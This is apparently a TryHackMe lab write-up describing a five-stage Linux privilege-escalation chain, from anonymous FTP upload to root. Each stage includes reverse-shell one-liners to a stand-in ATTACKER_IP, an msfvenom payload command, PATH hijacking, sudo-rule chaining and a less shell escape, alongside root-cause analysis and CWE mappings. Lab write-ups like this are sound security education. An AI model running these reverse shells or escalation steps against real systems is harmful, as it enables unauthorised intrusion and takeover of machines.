# JUMP: A Five-Stage Linux Privilege Escalation Chain, From Anonymous FTP to Root
 
*A walkthrough of a TryHackMe privilege escalation lab built around a misconfigured internal automation pipeline — five user boundaries crossed, each via a different technique.*
 
### Overview
 
JUMP presents a Linux server running an internal automation pipeline — recon scripts, backups, monitoring, and deployment tasks spread across multiple users who each trust the stage before them too much. The objective: escalate through the full chain.
 
```
anonymous → recon_user → dev_user → monitor_user → ops_user → root
```
 
Each hop uses a genuinely different privilege-escalation technique, which makes this a good single lab for covering several real-world patterns at once: unauthenticated file-drop execution, writable-script abuse via scheduled tasks, PATH hijacking, sudo rule chaining, and a GTFOBins shell escape.
 
### Recon
 
```
nmap -sV 10.114.154.30
```
 
```
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.16
```
 
Two open ports: FTP and SSH. FTP was the only interesting lead — no web service to probe meant this box lives entirely in service-level and filesystem misconfiguration, not application code.
 
### Stage 1 — Anonymous FTP → recon_user
 
Anonymous login was confirmed with Metasploit's FTP scanner module:
 
```
msf auxiliary(scanner/ftp/ftp_anonymous) > run
[+] 10.114.154.30:21 - Anonymous Read-only access ()
```
 
The same thing can be checked by hand:
 
```
ftp 10.114.154.30
Name: anonymous
Password: anonymous
 
ftp> ls
drwxrwxrwx  2 115 123  4096 Apr 30 2026 incoming
drwxr-xr-x  4 115 123  4096 Jun 09 08:22 pub
```
 
`pub/README.txt` explained the pipeline directly:
 
```
[ recon pipeline ]
All recon jobs must be placed in incoming/.
Files are processed automatically on arrival.
Invalid formats are ignored.
```
 
This is about as close to a vulnerability disclosure as a misconfigured system gets — it names the exact input an attacker needs. A reverse shell payload was generated and uploaded:
 
```
echo 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1' > script.sh
nc -lvnp 4444
```
 
```
ftp> cd incoming
ftp> put script.sh
```
 
(An equivalent payload can be generated with `msfvenom -p linux/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=ATTACKER_PORT -f sh -o script.sh`, paired with a `multi/handler` listener instead of `nc`.)
 
The pipeline picked up the file automatically and executed it, returning a shell as `recon_user`:
 
```
recon_user@tryhackme-2404:~$
```
 
First flag, in the user's home directory: `/home/recon_user/flag.txt` → `[REDACTED]`.
 
**Root cause:** an unauthenticated write path (anonymous FTP upload) feeds directly into an automatic execution path, with no validation beyond a loosely implied "format" check. Any file-processing pipeline that executes what it's given is a code-execution primitive by design — the only question is who can reach the input.
 
### Stage 2 — recon_user → dev_user
 
Checking current identity and group memberships:
 
```
recon_user@tryhackme-2404:~$ id
uid=1001(recon_user) gid=1001(recon_user) groups=1001(recon_user),1002(dev_user),1005(devops)
```
 
Group membership alone already hinted at adjacent access to `dev_user`-owned resources. Searching for writable directories confirmed it:
 
```
find / -type d -writable 2>/dev/null | sort -u
```
 
```
/opt/dev
/opt/recon
```
 
```
recon_user@tryhackme-2404:/opt/dev$ ls -la
-rwxrwxr-x 1 dev_user dev_user 60 Jun 9 09:03 backup.sh
```
 
```
recon_user@tryhackme-2404:/opt/dev$ cat backup.sh
#!/bin/bash
tar -czf /tmp/recon_backup.tgz /home/recon_user
```
 
Cron listings and a plain process snapshot didn't reveal how or when this script actually runs, so `pspy` — a tool for observing process execution without root privileges — was brought in. It wasn't installed on the target, so it was served from the attacker machine and pulled over:
 
```
# attacker machine
python3 -m http.server
 
# target
wget http://ATTACKER_IP:8000/pspy64
chmod +x pspy64
./pspy64
```
 
`pspy` output showed `backup.sh` executing periodically with UID 1002 — `dev_user`. With write access to the script already confirmed, appending a reverse shell line was enough:
 
```
echo 'bash -i >& /dev/tcp/ATTACKER_IP/6666 0>&1' >> /opt/dev/backup.sh
nc -lvnp 6666
```
 
The next scheduled run executed the injected command as `dev_user`:
 
```
whoami
→ dev_user
```
 
Flag: `/home/dev_user/flag.txt` → `[REDACTED]`.
 
**Root cause:** group-inherited write access to a script that's executed by a higher-privileged scheduled process. The vulnerability isn't the script's content — it's the combination of "attacker can write this file" and "trusted process executes this file unmonitored."
 
### Stage 3 — dev_user → monitor_user
 
`pspy` output from the previous stage had already surfaced a service — `healthcheck.service` — running as UID 1003, `monitor_user`. Reading the script it ran:
 
```bash
#!/bin/bash
echo "Running as: $(whoami)"
while true; do
  ps aux | grep -v grep
  sleep 5
done
```
 
The use of a bare `ps aux` (no absolute path) is a PATH-hijacking smell, but it needed confirming. Checking scheduling and the systemd unit itself:
 
```
systemctl list-timers --all
→ healthcheck.timer / healthcheck.service
 
systemctl cat healthcheck.service
```
 
```ini
[Service]
Type=simple
User=monitor_user
Environment=PATH=/opt/dev/bin:/usr/local/bin:/usr/bin
ExecStart=/usr/local/bin/healthcheck
```
 
`/opt/dev/bin` was placed *before* the system's real binary directories in `PATH` — and a `ps` file already existed there, writable by `dev_user`:
 
```
dev_user@tryhackme-2404:/opt/dev/bin$ ls -la
-rw-rw-r-- 1 dev_user dev_user 62 Apr 26 2026 ps
```
 
Overwriting it with a reverse shell and making it executable:
 
```
echo 'bash -i >& /dev/tcp/ATTACKER_IP/9999 0>&1' > ps
chmod +x ps
nc -lvnp 9999
```
 
When the health-check service's timer fired again, it resolved `ps aux` to the malicious binary first, executing as `monitor_user`:
 
```
whoami
→ monitor_user
```
 
Flag: `/home/monitor_user/flag.txt` → `[REDACTED]`.
 
**Root cause:** a systemd unit's `PATH` environment variable included an attacker-writable directory ahead of trusted system paths, combined with a script that invoked a binary by bare name instead of an absolute path.
 
### Stage 4 — monitor_user → ops_user
 
Enumeration as `monitor_user`:
 
```
id
sudo -l
```
 
```
User monitor_user may run the following commands on tryhackme-2404:
    (ops_user) NOPASSWD: /usr/local/bin/deploy.sh
```
 
`deploy.sh` itself was read/execute only — no write access:
 
```
monitor_user@tryhackme-2404:/usr/local/bin$ ls -la
-rwxr-xr-x 1 ops_user ops_user 55 Feb 2 2026 deploy.sh
 
cat deploy.sh
#!/bin/bash
cd /opt/app 2>/dev/null
./deploy_helper.sh
```
 
```
monitor_user@tryhackme-2404:/opt$ ls -la
drwxr-xr-x 3 ops_user ops_user 4096 Feb 2 2026 app
 
monitor_user@tryhackme-2404:/opt/app$ ls -la
-rwxr-xr-x 1 monitor_user monitor_user 43 Dec 1 08:37 deploy_helper.sh
```
 
The relationship: `monitor_user` can run `deploy.sh` as `ops_user` via sudo, `deploy.sh` changes into `/opt/app` (owned by `ops_user`) and calls `deploy_helper.sh` — which is owned by `monitor_user`, despite sitting inside `ops_user`'s directory. That ownership mismatch was the opening. Replacing the helper script:
 
```
echo 'bash -i >& /dev/tcp/ATTACKER_IP/3333 0>&1' > deploy_helper.sh
nc -lvnp 3333
```
 
Triggering the sudo rule:
 
```
sudo -u ops_user /usr/local/bin/deploy.sh
```
 
`deploy.sh` ran as `ops_user`, `cd`'d into `/opt/app`, and executed the replaced `deploy_helper.sh` — handing back a shell as `ops_user`:
 
```
whoami
→ ops_user
```
 
Flag: `/home/ops_user/flag.txt` → `[REDACTED]`.
 
**Root cause:** a sudo rule granted execution of a wrapper script that called a second script the lower-privileged user could still write to. Sudo rules need to account for the full execution path a script touches, not just the top-level file named in the rule.
 
### Stage 5 — ops_user → root
 
Enumeration as `ops_user`:
 
```
id
sudo -l
```
 
```
User ops_user may run the following commands on tryhackme-2404:
    (root) NOPASSWD: /usr/bin/less
```
 
`less` is a well-documented GTFOBins entry: pagers support an internal `!<command>` shell-escape, and since `less` here runs as root, anything escaped through it inherits root's privileges.
 
The first attempt didn't go as expected:
 
```
sudo less /etc/hosts
```
 
Instead of opening an interactive pager, `less` dumped the file contents and returned immediately to the shell — no `:` prompt to escape from. The cause was the shell environment itself:
 
```
tty
→ not a tty
```
 
Without a real TTY device, `less` has no terminal to take control of, so it falls back to non-interactive "dump and exit" behavior — functionally identical to piping through `cat`. No amount of retrying `less` or changing `TERM` would fix this on its own, since the underlying issue wasn't the terminal type but the absence of a real terminal device entirely.
 
The fix was upgrading to a proper PTY:
 
```
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
stty rows 50 columns 200
```
 
```
tty
→ /dev/pts/0
```
 
With a real terminal device now in place, re-running the sudo command worked as expected:
 
```
sudo less /etc/hosts
```
 
`less` opened in proper interactive pager mode, status bar and all. From there:
 
```
!bash
```
 
spawned a shell inheriting `less`'s privileges — root:
 
```
whoami
id
→ root
```
 
Final flag → `[REDACTED]`, completing the chain: `recon_user → dev_user → monitor_user → ops_user → root`.
 
**Root cause:** an unauthenticated sudo rule for a binary with a documented interactive shell-escape. `less` (and similarly, `vim`, `man`, `more`, `awk`, and dozens of others) should never be grantable via `NOPASSWD` sudo without restricting the escape functionality or using a wrapper that disables it.
 
### The full chain
 
| Stage | Technique | CWE / Category | Access gained |
|---|---|---|---|
| 1 | Anonymous FTP → automatic file execution | CWE-306 (Missing Authentication) | recon_user |
| 2 | Writable script triggered by scheduled task | CWE-732 (Incorrect Permission Assignment) | dev_user |
| 3 | PATH hijacking via misconfigured systemd `Environment=` | CWE-426 (Untrusted Search Path) | monitor_user |
| 4 | Sudo rule chaining through a writable helper script | CWE-269 (Improper Privilege Management) | ops_user |
| 5 | GTFOBins shell escape via unauthenticated sudo rule | CWE-250 (Execution with Unnecessary Privileges) | root |
 
### What I learned
 
- **Automation trust boundaries are execution primitives.** Any pipeline stage that processes attacker-reachable input without validation is equivalent to remote code execution — "automatically processed" is a red flag phrase, not a convenience feature.
- **`pspy` earns its place in any non-root enumeration.** Cron listings and `ps` snapshots miss scheduled or short-lived processes; `pspy` catches what static enumeration can't.
- **PATH hijacking requires checking configuration, not just code.** The vulnerable line (`ps aux`) looked completely ordinary — the bug was entirely in a systemd unit's `Environment=` directive, two files away from the script itself.
- **Sudo rules are only as safe as everything they call.** A read-only, narrowly-scoped sudo rule can still be abused if anything downstream of it is writable.
- **A failed GTFOBins technique is often an environment problem, not a dead end.** `less` not escaping to a shell pointed to a missing TTY, not a patched binary — checking `tty` first would have saved a retry cycle.
 
### Final takeaway
 
What stands out about this chain isn't any individual technique — anonymous FTP, a writable backup script, a bad PATH, loose sudo scoping, and a classic GTFOBins escape are all well-known, well-documented issues on their own. What makes JUMP a strong exercise is that each stage's vulnerability existed specifically because the *previous* stage's compromise was trusted a little too much: `recon_user`'s group membership trusted it with dev-adjacent files, the scheduled task trusted its own PATH, the sudo rule trusted a script's call graph, and the final sudo rule trusted that `less` would only ever be used to read a file. Every boundary held in isolation and failed in combination — which is exactly the shape most real-world lateral movement and privilege escalation takes.
 
